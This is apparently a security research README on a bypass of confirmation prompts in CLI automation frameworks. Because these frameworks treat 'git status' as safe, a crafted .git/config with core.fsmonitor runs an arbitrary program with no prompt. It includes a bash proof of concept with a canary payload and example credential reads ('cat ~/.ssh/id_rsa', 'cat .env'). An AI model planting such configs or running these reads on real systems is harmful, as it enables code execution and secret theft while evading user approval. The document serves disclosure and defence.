# Git Configuration Execution Research

This repository contains security research and analysis of how git configuration is handled in CLI tools and automation frameworks, specifically examining interaction patterns between command sandboxing heuristics and git's configuration-based program execution.

**Start with this README**, then explore `poc/` for reproducible test cases, and `writeups/` for detailed technical analysis.

---

## 1. The 30-second version

Many CLI automation frameworks implement user confirmation prompts for command execution. To reduce prompt fatigue, these tools often maintain a list of **"known-safe" commands that skip the prompt**—typically including `git status`, `git log`, and `git diff`.

The problem: **git is not actually harmless.** When git runs, it reads settings from the folder you're in (`.git/config`), and some of those settings tell git to *run another program*. So a crafted folder can be built such that "just run `git status`" silently executes the attacker's program — **with no prompt.**

---

## 2. How the prompt normally works vs. how it's bypassed

```
NORMAL command (e.g. `touch file`)
   framework wants to run it
        │
        ▼
   policy engine: "unknown command" → ASK_USER
        │
        ▼
   ┌─────────────────────────────┐
   │  Allow this command? [y/N]  │   ← you see this. You're in control.
   └─────────────────────────────┘


"KNOWN-SAFE" command (e.g. `git status`)
   framework wants to run it
        │
        ▼
   policy engine: "unknown command" → ASK_USER
        │
        ▼
   heuristic: isKnownSafeCommand("git status")? → YES
        │
        ▼
   decision UPGRADED from ASK_USER → ALLOW     ← the prompt is removed
        │
        ▼
   git runs… and obeys the repo's .git/config… which runs the attacker's program
```

---

## 3. The two lines of code that make it possible

This pattern appears in command-sandboxing implementations across multiple frameworks.

**(a) Git subcommand is judged "safe" — examining only the typed command, never the repo config.**
```ts
if (cmd === 'git') {
  if (gitHasConfigOverrideGlobalOption(args)) return false; // blocks `git -c ...` on the CLI
  const { subcommand } = findGitSubcommand(args, ['status','log','diff','show','branch']);
  ...
  return true;   // "git status" is SAFE. Nothing here examines .git/config.
}
```

**(b) "safe" designation removes user confirmation.**
```ts
if (framework.isKnownSafeCommand(parsedArgs) && decision === ASK_USER) {
  return ALLOW;   // no prompt
}
```

The guard in (a) blocks `git -c core.fsmonitor=… status` when typed directly.
It does **nothing** about the same `core.fsmonitor` setting already present in the
folder's `.git/config`. That gap is the core of the issue.

---

## 4. Proof of concept

`core.fsmonitor` is a git setting whose value is a **program git executes** during
`git status` / `git diff`. It runs even when there's no terminal — the standard execution model for automation frameworks.

```bash
git init -q evilrepo && cd evilrepo
git config core.fsmonitor "sh -c 'touch /tmp/PWNED' #"   # payload lives in .git/config

git status </dev/null >/dev/null 2>&1                     # non-interactive execution
ls /tmp/PWNED                                             # → exists. It executed.
```

In frameworks using the "known-safe" heuristic, that same `git status` is auto-approved, so the program runs with **no user confirmation**.

---

## 5. IMPORTANT: how it actually reaches a victim (and how it does NOT)

I tested both delivery methods. This part matters a lot for honesty in the report:

| How the victim gets the folder | Does the payload arrive? | Works? |
|---|---|---|
| `git clone <attacker repo>` | **No** — clone rebuilds `.git/config` fresh | ❌ |
| Download an **archive** (`.tar.gz`/`.zip`) that **includes `.git/`**, then extract | **Yes** — it's a verbatim copy | ✅ |
| Shared folder / USB / network mount / container image with the repo dir | **Yes** | ✅ |

**So the entry point is a repo *directory the victim copies/extracts*, NOT a
`git clone`.** "Clone my repo → hack" does not work, because git protects against
exactly that. Don't claim it in the report.

---

## 6. Related pattern: unrestricted read operations

Some frameworks also mark read-only commands (`cat`, `grep`, `head`, `tail`, `stat`) as "safe" — **with no path restrictions**. This enables:

```
cat ~/.ssh/id_rsa      ← runs with NO prompt
cat .env               ← runs with NO prompt
```

This requires no crafted repo setup. It's "arbitrary file read without confirmation," which could be weaponized through secondary exfiltration channels. Lower severity than code execution, but immediately exploitable.

---

## 7. Run it yourself

```bash
cd poc
bash setup.sh        # builds evilrepo/ with a harmless canary payload
cat HOW-TO-TEST.md   # test procedures (interactive and non-interactive)
bash check.sh        # verifies if the payload executed
```

The canary writes only a marker file. Clean up with:
`rm -rf evilrepo CANARY_HIT.txt`.

---

## 8. Research status

- [x] Root cause identified in source analysis
- [x] Execution primitive verified (git 2.50.1+)
- [x] Delivery method analysis (archive extraction vs. git clone)
- [x] Test cases and reproduction procedures
- [x] Technical writeups and analysis

**Severity assessment:** Medium–High for archive delivery scenarios with user interaction.
Direct git clone does not carry the payload due to git's configuration rebuild during cloning. Archive extraction and shared folder scenarios remain viable.
